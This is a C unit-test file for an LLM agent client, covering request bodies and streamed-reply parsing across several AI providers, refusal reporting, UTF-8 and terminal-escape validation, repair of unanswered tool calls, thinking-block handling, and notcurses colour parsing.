    CHECK(jstr_at(j, "messages.1.content.0.text") && strstr(jstr_at(j, "messages.1.content.0.text"), "[called advisor]") && !jget(j, "messages.1.content.1"));
    CHECK_STR(jstr_at(j, "messages.2.content.0.type"), "text");
    CHECK(jstr_at(j, "messages.2.content.0.text") && strstr(jstr_at(j, "messages.2.content.0.text"), "[advisor result]\nadvice text"));
    cJSON_Delete(j); free(body); cJSON_Delete(dem);

    /* a demoted result before a real one: the tool_result still comes first in the user message */
    cJSON *both = cJSON_Parse("[{\"role\":\"user\",\"content\":\"go\"},"
                              "{\"role\":\"assistant\",\"content\":\"\",\"tool_calls\":[{\"id\":\"call_adv_1\",\"function\":{\"name\":\"advisor\",\"arguments\":{}}},"
                              "{\"id\":\"toolu_b\",\"function\":{\"name\":\"bash\",\"arguments\":{\"command\":\"ls\"}}}]},"
                              "{\"role\":\"tool\",\"tool_name\":\"advisor\",\"tool_call_id\":\"call_adv_1\",\"content\":\"advice text\"},"
                              "{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"toolu_b\",\"content\":\"out\"}]");
    body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, both, bash_only, 64000, NULL, false, -1, false);
    j = cJSON_Parse(body);
    CHECK_STR(jstr_at(j, "messages.2.content.0.type"), "tool_result"); CHECK_STR(jstr_at(j, "messages.2.content.0.tool_use_id"), "toolu_b");
    CHECK_STR(jstr_at(j, "messages.2.content.1.type"), "text");
    CHECK(jstr_at(j, "messages.2.content.1.text") && strstr(jstr_at(j, "messages.2.content.1.text"), "[advisor result]"));
    cJSON_Delete(j); free(body); cJSON_Delete(both);

    /* more tool_use blocks than the table holds: the message is rebuilt, so no tool_use is left without its tool_result */
    {
        sbuf big; sb_init(&big);
        sb_puts(&big, "[{\"role\":\"user\",\"content\":\"go\"},{\"role\":\"assistant\",\"content\":\"\",\"provider_content\":[");
        for (int k = 0; k < 66; k++) sb_printf(&big, "%s{\"type\":\"tool_use\",\"id\":\"toolu_%d\",\"name\":\"bash\",\"input\":{}}", k ? "," : "", k);
        sb_puts(&big, "],\"tool_calls\":[");
        for (int k = 0; k < 66; k++) sb_printf(&big, "%s{\"id\":\"toolu_%d\",\"function\":{\"name\":\"bash\",\"arguments\":{}}}", k ? "," : "", k);
        sb_puts(&big, "]}");
        for (int k = 0; k < 66; k++) sb_printf(&big, ",{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"toolu_%d\",\"content\":\"r\"}", k);
        sb_puts(&big, "]");
        cJSON *many = cJSON_Parse(big.data); sb_free(&big);
        body = provider_turn_body("anthropic:claude-haiku-4-5", &haiku, many, bash_only, 64000, NULL, false, -1, false);
        j = cJSON_Parse(body);
        int uses = 0, results = 0;
        cJSON *mm, *bb;
        cJSON_ArrayForEach(mm, jget(j, "messages")) {
            cJSON_ArrayForEach(bb, jget(mm, "content")) {
                const char *ty = jstr_at(bb, "type");
                if (ty && !strcmp(ty, "tool_use")) uses++;
                if (ty && !strcmp(ty, "tool_result")) results++;
            }
        }
        CHECK(uses == 64 && results == 64);
        cJSON_Delete(j); free(body); cJSON_Delete(many);
    }
    cJSON_Delete(bash_only);

    /* a refusal is the turn's answer. The advisor's parser still reports it as a failure and returns nothing */
    memset(&st, 0, sizeof st);
    const char *REF = "{\"content\":[],\"stop_reason\":\"refusal\",\"stop_details\":{\"type\":\"refusal\",\"category\":\"cyber\"}}";
    msg = provider_turn_reply("anthropic:claude-fable-5", REF, 200, &st, err, sizeof err);
    CHECK(msg && strstr(jstr_at(msg, "content"), "claude-fable-5 declined to answer (refusal: cyber)") && !jget(msg, "tool_calls"));
    CHECK_STR(st.done_reason, "stop");
    cJSON_Delete(msg);
    t = provider_parse_reply("anthropic:claude-fable-5", REF, 200, &st, err, sizeof err);
    CHECK(!t && strstr(err, "declined") && strstr(err, "cyber"));

    /* the same conversation to a Chat Completions provider: the stored one, translated at the wire */
    {
        model_info gm; provider_parse_model("google:gemini-4-neon", NULL, &gm);
        body = provider_turn_body("google:gemini-4-neon", &gm, msgs, tools, 64000, "high", false, -1, false);
        j = cJSON_Parse(body);
        CHECK_STR(jstr_at(j, "model"), "gemini-4-neon"); CHECK(!jget(j, "max_tokens") && !jget(j, "max_completion_tokens"));   /* its own cap */
        CHECK_STR(jstr_at(j, "reasoning_effort"), "high"); CHECK(!jget(j, "stream_options") && jget(j, "stream") && !cJSON_IsTrue(jget(j, "stream")));
        CHECK_STR(jstr_at(j, "tool_choice"), "auto"); CHECK_STR(jstr_at(j, "tools.0.function.name"), "bash");
        CHECK_STR(jstr_at(j, "messages.2.tool_calls.0.id"), "toolu_bash");
        CHECK_STR(jstr_at(j, "messages.2.tool_calls.0.function.arguments"), "{\"command\":\"echo hi\"}");   /* a string on the wire */
        CHECK_STR(jstr_at(j, "messages.2.tool_calls.0.extra_content.google.thought_signature"), "skip_thought_signature_validator");   /* a call of another model's */
        CHECK_STR(jstr_at(j, "messages.3.role"), "tool"); CHECK_STR(jstr_at(j, "messages.3.tool_call_id"), "toolu_bash"); CHECK_STR(jstr_at(j, "messages.3.name"), "bash");
        cJSON_Delete(j); free(body);

        /* Gemini's reply: the signature stays on its call, and goes back as it came — on the first of two calls only */
        memset(&st, 0, sizeof st);
        cJSON *gm_reply = provider_turn_reply("google:gemini-4-neon",
            "{\"choices\":[{\"finish_reason\":\"tool_calls\",\"message\":{\"role\":\"assistant\",\"content\":null,\"tool_calls\":["
            "{\"id\":\"call_a\",\"type\":\"function\",\"extra_content\":{\"google\":{\"thought_signature\":\"SIG-A\"}},\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"ls\\\"}\"}},"
            "{\"id\":\"call_b\",\"type\":\"function\",\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"pwd\\\"}\"}}]}}],"
            "\"usage\":{\"prompt_tokens\":120,\"completion_tokens\":9,\"prompt_tokens_details\":{\"cached_tokens\":100}}}", 200, &st, err, sizeof err);
        CHECK(gm_reply && !jget(gm_reply, "provider_content"));
        CHECK_STR(jstr_at(gm_reply, "tool_calls.0.extra_content.google.thought_signature"), "SIG-A"); CHECK(!jget(gm_reply, "tool_calls.1.extra_content"));
        CHECK_STR(jstr_at(gm_reply, "tool_calls.1.function.arguments.command"), "pwd");   /* arguments are an object in the stored shape */
        CHECK(st.prompt_tokens == 120 && st.cache_read == 100 && st.cache_write == 0 && st.eval_tokens == 9);   /* the cached part is a part of the prompt */
        cJSON *conv = cJSON_Parse("[{\"role\":\"user\",\"content\":\"go\"}]");
        cJSON_AddItemToArray(conv, gm_reply);
        cJSON *r1 = cJSON_Parse("{\"role\":\"tool\",\"content\":\"a\"}"), *r2 = cJSON_Parse("{\"role\":\"tool\",\"content\":\"b\"}");
        cJSON_AddItemToArray(conv, r1); cJSON_AddItemToArray(conv, r2);   /* results with no id: matched to the calls in order */
        body = provider_turn_body("google:gemini-4-neon", &gm, conv, NULL, 64000, NULL, false, -1, true);
        j = cJSON_Parse(body);
        CHECK(cJSON_IsTrue(jget(j, "stream")) && cJSON_IsTrue(jget(j, "stream_options.include_usage")) && !jget(j, "reasoning_effort") && !jget(j, "tools"));
        CHECK_STR(jstr_at(j, "messages.1.tool_calls.0.extra_content.google.thought_signature"), "SIG-A");
        CHECK(!jget(j, "messages.1.tool_calls.1.extra_content"));   /* only the first call of a step carries one */
        CHECK_STR(jstr_at(j, "messages.2.tool_call_id"), "call_a"); CHECK_STR(jstr_at(j, "messages.3.tool_call_id"), "call_b"); CHECK_STR(jstr_at(j, "messages.3.name"), "bash");
        cJSON_Delete(j); free(body);
        /* …and to a provider that does not know the field: neither the signature nor the name is sent */
        body = provider_turn_body("openai:gpt-5.2", &oai, conv, NULL, 4000, "xhigh", false, -1, false);
        j = cJSON_Parse(body);
        CHECK(!jget(j, "messages.1.tool_calls.0.extra_content") && !jget(j, "messages.2.name") && !strstr(body, "thought_signature"));
        CHECK(cJSON_GetNumberValue(jget(j, "max_completion_tokens")) == 4000); CHECK_STR(jstr_at(j, "reasoning_effort"), "xhigh");
        cJSON_Delete(j); free(body);
        body = provider_turn_body("openai:gpt-5.2", &oai, conv, NULL, 4000, "off", false, -1, false);
        j = cJSON_Parse(body); CHECK_STR(jstr_at(j, "reasoning_effort"), "none"); cJSON_Delete(j); free(body);
        body = provider_turn_body("deepseek:deepseek-flash", &oai, conv, NULL, 4000, "high", false, -1, false);   /* its levels are not OpenAI's: none is sent */
        j = cJSON_Parse(body); CHECK(!jget(j, "reasoning_effort") && cJSON_GetNumberValue(jget(j, "max_tokens")) == 4000); cJSON_Delete(j); free(body);
        cJSON_Delete(conv);
    }
    cJSON_Delete(msgs); cJSON_Delete(tools);
}

/* ---------- a streamed Chat Completions reply: chunks into one assistant message ---------- */
static void test_cc_stream(void) {
    chat_stats st; char err[256];
    /* OpenAI's way: text, one call whose arguments come in parts, a last chunk with the usage and no choices */
    cJSON *m = provider_stream_parse(
        "data: {\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Let me \"}}]}\n\n"
        "data: {\"choices\":[{\"index\":0,\"delta\":{\"content\":\"look.\"}}]}\n\n"
        "data: {\"choices\":[{\"index\":0,\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"call_1\",\"type\":\"function\",\"function\":{\"name\":\"bash\",\"arguments\":\"\"}}]}}]}\n\n"
        "data: {\"choices\":[{\"index\":0,\"delta\":{\"tool_calls\":[{\"index\":0,\"function\":{\"arguments\":\"{\\\"comm\"}}]}}]}\n\n"
        "data: {\"choices\":[{\"index\":0,\"delta\":{\"tool_calls\":[{\"index\":0,\"function\":{\"arguments\":\"and\\\":\\\"ls\\\"}\"}}]}}]}\n\n"
        "data: {\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"tool_calls\"}]}\n\n"
        "data: {\"choices\":[],\"usage\":{\"prompt_tokens\":50,\"completion_tokens\":7,\"prompt_tokens_details\":{\"cached_tokens\":40}}}\n\n"
        "data: [DONE]\n\n", &st, err, sizeof err);
    CHECK(m != NULL);
    CHECK_STR(jstr_at(m, "role"), "assistant"); CHECK_STR(jstr_at(m, "content"), "Let me look.");
    CHECK(cJSON_GetArraySize(jget(m, "tool_calls")) == 1);
    CHECK_STR(jstr_at(m, "tool_calls.0.id"), "call_1"); CHECK_STR(jstr_at(m, "tool_calls.0.function.name"), "bash");
    CHECK_STR(jstr_at(m, "tool_calls.0.function.arguments.command"), "ls");   /* the parts are one object */
    CHECK(!jget(m, "tool_calls.0.extra_content"));
    CHECK(st.prompt_tokens == 50 && st.eval_tokens == 7 && st.cache_read == 40 && st.cache_write == 0); CHECK_STR(st.done_reason, "stop");
    cJSON_Delete(m);

    /* Gemini's: every call at index 0, told apart by their id; the signature on the first */
    m = provider_stream_parse(
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"fc_a\",\"extra_content\":{\"google\":{\"thought_signature\":\"SIG-A\"}},"
        "\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"ls\\\"}\"}}]}}]}\n\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"fc_b\",\"function\":{\"name\":\"read_file\",\"arguments\":\"{\\\"path\\\":\\\"x\\\"}\"}}]}}]}\n\n"
        "data: {\"choices\":[{\"delta\":{},\"finish_reason\":\"stop\"}],\"usage\":{\"prompt_tokens\":9,\"completion_tokens\":3}}\n\n", &st, err, sizeof err);
    CHECK(m && cJSON_GetArraySize(jget(m, "tool_calls")) == 2);
    CHECK_STR(jstr_at(m, "tool_calls.0.id"), "fc_a"); CHECK_STR(jstr_at(m, "tool_calls.0.extra_content.google.thought_signature"), "SIG-A");
    CHECK_STR(jstr_at(m, "tool_calls.0.function.arguments.command"), "ls");
    CHECK_STR(jstr_at(m, "tool_calls.1.id"), "fc_b"); CHECK_STR(jstr_at(m, "tool_calls.1.function.name"), "read_file"); CHECK(!jget(m, "tool_calls.1.extra_content"));
    CHECK_STR(jstr_at(m, "tool_calls.1.function.arguments.path"), "x");
    CHECK_STR(jstr_at(m, "content"), ""); CHECK(st.prompt_tokens == 9);
    cJSON_Delete(m);

    /* … or with no id at all: a name where the slot has one is the next call, and they are numbered */
    m = provider_stream_parse(
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"a\\\"}\"}}]}}]}\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"b\\\"}\"}}]}}]}\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"function\":{\"name\":\"\",\"arguments\":\"\"}}]},\"finish_reason\":\"tool_calls\"}]}\n", &st, err, sizeof err);
    CHECK(m && cJSON_GetArraySize(jget(m, "tool_calls")) == 2);
    CHECK_STR(jstr_at(m, "tool_calls.0.id"), "call_1"); CHECK_STR(jstr_at(m, "tool_calls.1.id"), "call_2");
    CHECK_STR(jstr_at(m, "tool_calls.0.function.arguments.command"), "a"); CHECK_STR(jstr_at(m, "tool_calls.1.function.arguments.command"), "b");
    cJSON_Delete(m);

    /* two calls with their own indexes, their pieces interleaved */
    m = provider_stream_parse(
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"x\",\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\"\"}},"
        "{\"index\":1,\"id\":\"y\",\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\"\"}}]}}]}\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":1,\"function\":{\"arguments\":\":\\\"two\\\"}\"}},{\"index\":0,\"function\":{\"arguments\":\":\\\"one\\\"}\"}}]}}]}\n", &st, err, sizeof err);
    CHECK(m && cJSON_GetArraySize(jget(m, "tool_calls")) == 2);
    CHECK_STR(jstr_at(m, "tool_calls.0.function.arguments.command"), "one"); CHECK_STR(jstr_at(m, "tool_calls.1.function.arguments.command"), "two");
    cJSON_Delete(m);

    /* arguments that never became JSON stay text; a call with no name is not a call; thinking is not part of the reply; a cap is "length" */
    m = provider_stream_parse(
        "data: {\"choices\":[{\"delta\":{\"reasoning_content\":\"hmm\"}}]}\n"
        "data: {\"choices\":[{\"delta\":{\"content\":\"cut\"}}]}\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"z\",\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"comm\"}}]},\"finish_reason\":\"length\"}]}\n"
        "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":1,\"id\":\"w\",\"function\":{\"arguments\":\"{}\"}}]}}]}\n", &st, err, sizeof err);
    CHECK(m && cJSON_GetArraySize(jget(m, "tool_calls")) == 1);
    CHECK_STR(jstr_at(m, "content"), "cut"); CHECK_STR(jstr_at(m, "tool_calls.0.function.arguments"), "{\"comm"); CHECK_STR(st.done_reason, "length");
    cJSON_Delete(m);

    /* errors: an event's, and a body that is no event stream at all (Gemini's is an array over several lines) */
    m = provider_stream_parse("data: {\"error\":{\"message\":\"overloaded\",\"type\":\"server_error\"}}\n", &st, err, sizeof err);
    CHECK(!m && !strcmp(err, "overloaded"));
    m = provider_stream_parse("[{\n  \"error\": {\n    \"code\": 400,\n    \"message\": \"Function call is missing a thought_signature\",\n    \"status\": \"INVALID_ARGUMENT\"\n  }\n}]\n", &st, err, sizeof err);
    CHECK(!m && strstr(err, "thought_signature"));   /* the lines are kept, so that status_error can read them whole */
    m = provider_stream_parse("", &st, err, sizeof err);
    CHECK(m && !strcmp(jstr_at(m, "content"), "") && !jget(m, "tool_calls")); cJSON_Delete(m);
    /* …and status_error() reads that body whole, array and all */
    char said[512];
    free(provider_parse_reply("google:gemini-4-neon", "[{\n  \"error\": {\"code\": 400, \"message\": \"bad thing\"}\n}]", 400, &st, said, sizeof said));
    CHECK(strstr(said, "Google answered 400: bad thing"));
}

/* ---------- what a request body must satisfy: valid UTF-8, every call answered ---------- */
static void test_wellformed(void) {
    /* tail_incomplete: a chunk that ends inside an escape sequence or a UTF-8 character */
    CHECK(!tail_incomplete("abc", 3));
    CHECK(tail_incomplete("x\x1b[38;5", 7));                              /* CSI cut in the parameters */
    CHECK(!tail_incomplete("x\x1b[0m", 6));                               /* CSI complete */
    CHECK(tail_incomplete("\xe2\x94", 2));                                /* a 3-byte character cut short */
    CHECK(!tail_incomplete("\xe2\x94\x80", 3));                          /* … complete */
    CHECK(tail_incomplete("\x1b]8;;u", 6));                                /* OSC without its end */
    CHECK(!tail_incomplete("\x1b]8;;u\x07", 7));                          /* … ended by BEL */
    CHECK(tail_incomplete("a\x1b", 2));                                   /* a lone ESC */
    CHECK(!tail_incomplete("a\x1b" "7", 3));                                 /* ESC 7 is two bytes */
    CHECK(tail_incomplete("a\x1b(", 3));                                  /* ESC ( wants its final byte */
    CHECK(!tail_incomplete("a\x1b(B", 4));
    /* utf8_ok: good sequences pass, every kind of bad byte fails */
    CHECK(utf8_ok("plain ascii", 11));
    CHECK(utf8_ok("æøå €  𝄞", strlen("æøå €  𝄞")));                      /* 2-, 3- and 4-byte characters */
    CHECK(!utf8_ok("a\xC3", 2));                                       /* a character cut short */
    CHECK(!utf8_ok("\x80rest", 5));                                    /* a bare continuation byte */
    CHECK(!utf8_ok("\xC0\xAF", 2));                                   /* overlong */
    CHECK(!utf8_ok("\xED\xA0\x80", 3));                              /* UTF-16 surrogate */
    CHECK(!utf8_ok("\xF4\x90\x80\x80", 4));                         /* above U+10FFFF */
    CHECK(!utf8_ok("\xFF", 1));

    /* utf8_fix: invalid bytes become U+FFFD, valid text is untouched */
    char *f = utf8_fix("ok \xC3 mid \xE2\x82\xAC end \xFF");
    CHECK_STR(f, "ok \xEF\xBF\xBD mid \xE2\x82\xAC end \xEF\xBF\xBD");
    CHECK(utf8_ok(f, strlen(f)));
    free(f);

    /* utf8_cut: never splits a character, never longer than asked */
    const char *u = "ab\xC3\xA6\xC3\xA6";                               /* ab, æ, æ: 6 bytes */
    CHECK(utf8_cut(u, 6, 3) == 2);                                         /* 3 would end inside the first æ */
    CHECK(utf8_cut(u, 6, 4) == 4);
    CHECK(utf8_cut(u, 6, 9) == 6);

    /* messages_repair: a stopped request's calls get their results */
    const char *orphan =
        "[{\"role\":\"user\",\"content\":\"go\"},"
        "{\"role\":\"assistant\",\"content\":\"\",\"tool_calls\":["
            "{\"id\":\"t1\",\"function\":{\"name\":\"bash\",\"arguments\":{}}},"
            "{\"id\":\"t2\",\"function\":{\"name\":\"read_file\",\"arguments\":{}}}]},"
        "{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"t1\",\"content\":\"done\"},"
        "{\"role\":\"user\",\"content\":\"continue\"}]";
    cJSON *msgs = cJSON_Parse(orphan);
    CHECK(msgs != NULL);
    CHECK(messages_repair(msgs) == 1);                                     /* t2 only: t1 was answered */
    CHECK(cJSON_GetArraySize(msgs) == 5);
    cJSON *r = cJSON_GetArrayItem(msgs, 3);                                /* t2's result sits after the existing result */
    CHECK_STR(jstr_at(r, "tool_call_id"), "t2");
    CHECK_STR(jstr_at(r, "tool_name"), "read_file");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(msgs, 4), "role"), "user");          /* the user's message stays last */
    CHECK(messages_repair(msgs) == 0);                                     /* a second pass finds nothing to mend */

    /* a call answered by a later result of a *different* reply is not answered for this one */
    cJSON *twice = cJSON_Parse(
        "[{\"role\":\"assistant\",\"content\":\"\",\"tool_calls\":[{\"id\":\"x\",\"function\":{\"name\":\"bash\"}}]},"
        "{\"role\":\"user\",\"content\":\"hi\"},"
        "{\"role\":\"tool\",\"tool_call_id\":\"x\",\"content\":\"late\"}]");
    CHECK(messages_repair(twice) == 1);
    CHECK(cJSON_GetArraySize(twice) == 4);
    CHECK(messages_repair(twice) == 0);                                    /* a conversation with every call answered: nothing added */
    CHECK(cJSON_GetArraySize(twice) == 4);
    CHECK_STR(jstr_at(cJSON_GetArrayItem(twice, 1), "tool_call_id"), "x");
    cJSON_Delete(twice);

    /* invalid UTF-8 already in the conversation (a saved session, an old cut) is mended in place */
    cJSON *bad = cJSON_CreateArray();
    cJSON *m = cJSON_CreateObject();
    cJSON_AddStringToObject(m, "role", "tool");
    cJSON_AddStringToObject(m, "content", "output \xE2\x82 cut");
    cJSON_AddItemToArray(bad, m);
    CHECK(messages_repair(bad) == 1);
    CHECK(utf8_ok(jstr_at(m, "content"), strlen(jstr_at(m, "content"))));
    CHECK_STR(jstr_at(m, "content"), "output \xEF\xBF\xBD\xEF\xBF\xBD cut");   /* E2 and 82: two bad bytes */
    CHECK(messages_repair(bad) == 0);
    cJSON_Delete(bad);
    cJSON_Delete(msgs);

    /* messages_drop_thinking: a changed prefix drops thinking and redacted_thinking, and leaves the turn */
    cJSON *th = cJSON_Parse(
        "[{\"role\":\"assistant\",\"content\":\"a\",\"provider_content\":["
            "{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s1\"},"
            "{\"type\":\"text\",\"text\":\"a\"}]},"
         "{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"t\",\"content\":\"done\"},"
         "{\"role\":\"assistant\",\"content\":\"\",\"tool_calls\":[{\"id\":\"t\",\"function\":{\"name\":\"bash\",\"arguments\":\"{}\"}}],"
            "\"provider_content\":["
            "{\"type\":\"redacted_thinking\",\"data\":\"x\"},"
            "{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s2\"},"
            "{\"type\":\"tool_use\",\"id\":\"t\",\"name\":\"bash\",\"input\":{},\"caller\":{\"type\":\"direct\"}}]}]");
    CHECK(th != NULL);
    CHECK(messages_has_thinking(th, 0) && messages_has_thinking(th, 2) && !messages_has_thinking(th, 3));
    CHECK(!messages_has_thinking(NULL, 0) && messages_drop_thinking(NULL, 0) == 0 && messages_drop_thinking(th, -1) == 0);
    CHECK(messages_drop_thinking(th, 2) == 2);                                 /* the later turn only: redacted_thinking and thinking */
    CHECK(messages_has_thinking(th, 0) && !messages_has_thinking(th, 2));      /* the earlier block stays: no gap is opened in front of it */
    CHECK_STR(jstr_at(cJSON_GetArrayItem(th, 2), "provider_content.0.type"), "tool_use");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(th, 2), "provider_content.0.id"), "t");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(th, 2), "provider_content.0.caller.type"), "direct");
    CHECK_STR(jstr_at(cJSON_GetArrayItem(th, 2), "tool_calls.0.id"), "t");     /* the call the conversation speaks stays too */
    CHECK(messages_drop_thinking(th, 0) == 1);                                 /* the one block the first turn still held */
    CHECK_STR(jstr_at(cJSON_GetArrayItem(th, 0), "provider_content.0.type"), "text");
    CHECK(messages_drop_thinking(th, 0) == 0);
    cJSON *only = cJSON_Parse("[{\"role\":\"assistant\",\"content\":\"\",\"provider_content\":[{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s\"}]}]");
    CHECK(messages_drop_thinking(only, 0) == 1);
    CHECK(!cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(only, 0), "provider_content"));   /* an empty block list is not a reply */
    CHECK(!messages_has_thinking(only, 0));
    cJSON_Delete(only);
    cJSON_Delete(th);

    /* a block records the prefix it was signed against. Rewriting an earlier tool result cuts from
     * the first block that saw the old text; the block before that result still matches. A block
     * with no record is not guessed at. */
    cJSON *live = cJSON_Parse(
        "[{\"role\":\"user\",\"content\":\"go\"},"
         "{\"role\":\"assistant\",\"content\":\"a\",\"provider_content\":["
            "{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s1\"},{\"type\":\"text\",\"text\":\"a\"}]},"
         "{\"role\":\"tool\",\"tool_name\":\"bash\",\"tool_call_id\":\"t\",\"content\":\"0123456789 the full output\"},"
         "{\"role\":\"assistant\",\"content\":\"b\",\"provider_content\":["
            "{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s2\"},{\"type\":\"text\",\"text\":\"b\"}]}]");
    CHECK(live != NULL);
    messages_note_thinking(live, 0);                                          /* a user message: nothing to record */
    CHECK(!cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(live, 0), "think_bind"));
    messages_note_thinking(live, 1);
    messages_note_thinking(live, 3);
    CHECK(cJSON_IsString(cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(live, 1), "think_bind")));
    CHECK(messages_thinking_cut(live) == -1);
    cJSON_SetValuestring(cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(live, 2), "content"),
                         "[earlier output elided to save context; bash returned 24 bytes]\n0123…");
    CHECK(messages_thinking_cut(live) == 3);                                  /* s1 is before the edit, s2 is after it */
    CHECK(messages_drop_thinking(live, 3) == 1);
    CHECK(messages_thinking_cut(live) == -1);
    CHECK(messages_has_thinking(live, 1) && !messages_has_thinking(live, 3));
    CHECK(!cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(live, 3), "think_bind"));
    cJSON_Delete(live);
    cJSON *bare = cJSON_Parse(
        "[{\"role\":\"tool\",\"content\":\"full\"},"
         "{\"role\":\"assistant\",\"content\":\"a\",\"provider_content\":[{\"type\":\"thinking\",\"thinking\":\"\",\"signature\":\"s\"}]}]");
    cJSON_SetValuestring(cJSON_GetObjectItemCaseSensitive(cJSON_GetArrayItem(bare, 0), "content"), "changed");
    CHECK(messages_thinking_cut(bare) == -1);                                 /* no think_bind: not this call's to decide */
    CHECK(messages_thinking_cut(NULL) == -1);
    cJSON_Delete(bare);
}

/* ---------- the notcurses frontend's pure half: SGR, the palette, the cells ---------- */
/* the close button's cells (every modal's "[×]"): the banner's old arithmetic, from any origin */
static void test_close_x(void) {
    int c0, c1;
    close_x_cols(1, 80, &c0, &c1);   /* ANSI: columns count from 1; the box spans 1..80, its corner is 80 */
    CHECK(c0 == 77 && c1 == 79);   /* three cells, the last one left of the corner */
    CHECK(c1 - c0 + 1 == BANNER_X_W);
    close_x_cols(0, 80, &c0, &c1);   /* notcurses: from 0 */
    CHECK(c0 == 76 && c1 == 78);
    close_x_cols(10, 40, &c0, &c1);  /* a box that does not start at the edge */
    CHECK(c0 == 46 && c1 == 48);
    close_x_cols(0, 100, &c0, &c1);  /* what main.c's box_lines used: bw - BANNER_X_FROM_RIGHT - BANNER_X_W / 2 */
    CHECK(c0 == 100 - BANNER_X_FROM_RIGHT - BANNER_X_W / 2);
}
static void test_copy_key(void) {
    CHECK(nc_copy_key(false, 'c', true, false));    /* Ctrl+c */
    CHECK(nc_copy_key(false, 'C', true, false));    /* Ctrl+C, notcurses' capital for a letter with Ctrl */
    CHECK(nc_copy_key(false, 3, false, false));     /* the control character */
    CHECK(nc_copy_key(false, 'c', false, true));    /* Cmd+c (super) */
    CHECK(nc_copy_key(false, 'C', false, true));
    CHECK(!nc_copy_key(true, 'c', true, false));    /* a release copies nothing: one copy per press */
    CHECK(!nc_copy_key(false, 'c', false, false));  /* a plain c is typed */
    CHECK(!nc_copy_key(false, 'd', true, false));   /* Ctrl+D is not copy */
    CHECK(!nc_copy_key(false, 'v', true, false));
}

static void test_nc_pure(void) {
    nc_style st = { NC_DEFAULT, NC_DEFAULT, 0 };
    /* SGR: colours, styles, resets */
    CHECK(nc_sgr_parse("\x1b[31m", 5, &st) == 5 && st.fg == 0xbf616au);
    CHECK(nc_sgr_parse("\x1b[1002m", 7, &st) == 7 && st.bg == 0x2c3445u);   /* the theme roles, as the notcurses screen draws them */
    CHECK(nc_sgr_parse("\x1b[1001m", 7, &st) == 7 && st.fg == 0xefbcffu);
    st.bg = NC_DEFAULT; st.fg = NC_DEFAULT;
    CHECK(nc_sgr_parse("\x1b[1;3m", 6, &st) == 6 && (st.styles & NC_ST_BOLD) && (st.styles & NC_ST_ITALIC));
    CHECK(nc_sgr_parse("\x1b[22m", 5, &st) == 5 && !(st.styles & NC_ST_BOLD));
    CHECK(nc_sgr_parse("\x1b[38;5;208m", strlen("\x1b[38;5;208m"), &st) == strlen("\x1b[38;5;208m") && st.fg == g_theme->accent);   /* the theme's orange */
    CHECK(nc_sgr_parse("\x1b[48;2;1;2;3m", strlen("\x1b[48;2;1;2;3m"), &st) == strlen("\x1b[48;2;1;2;3m") && st.bg == 0x010203u);
    /* the location line's rose (256-colour 132, LOC_ROSE in term.c): the index maps to #af5f87, and no style comes with it */
    st = (nc_style){ NC_DEFAULT, NC_DEFAULT, 0 };
    CHECK(nc_sgr_parse("\x1b[38;5;132m", strlen("\x1b[38;5;132m"), &st) == strlen("\x1b[38;5;132m") && st.fg == 0xaf5f87u && st.styles == 0);
    CHECK(nc_sgr_parse("\x1b[m", 3, &st) == 3 && st.fg == NC_DEFAULT && st.styles == 0);   /* ESC[m is a reset */
    CHECK(nc_sgr_parse("\x1b[97m", 5, &st) == 5 && st.fg == g_theme->text);   /* a bright white is the theme's text: the basic codes are the theme's */
    CHECK(nc_sgr_parse("\x1b[31m", 5, &st) == 5 && st.fg == g_theme->bad);   /* 31 is the theme's red on both screens */
    /* a CSI that is not SGR is consumed and changes nothing; a private mode too */
    st.fg = 0x123456;
    CHECK(nc_sgr_parse("\x1b[2K", 4, &st) == 4 && st.fg == 0x123456);
    CHECK(nc_sgr_parse("\x1b[?25h", 6, &st) == 6 && st.fg == 0x123456);
    CHECK(nc_sgr_parse("abc", 3, &st) == 0);                                     /* not an escape at all */
    CHECK(nc_sgr_parse("\x1b[31", 4, &st) == 4);                                  /* unterminated: the rest is the escape */
    /* the palette: the 6x6x6 cube and the grey ramp */
    CHECK(nc_color256(16) == 0x000000u && nc_color256(231) == 0xffffffu && nc_color256(232) == 0x080808u);
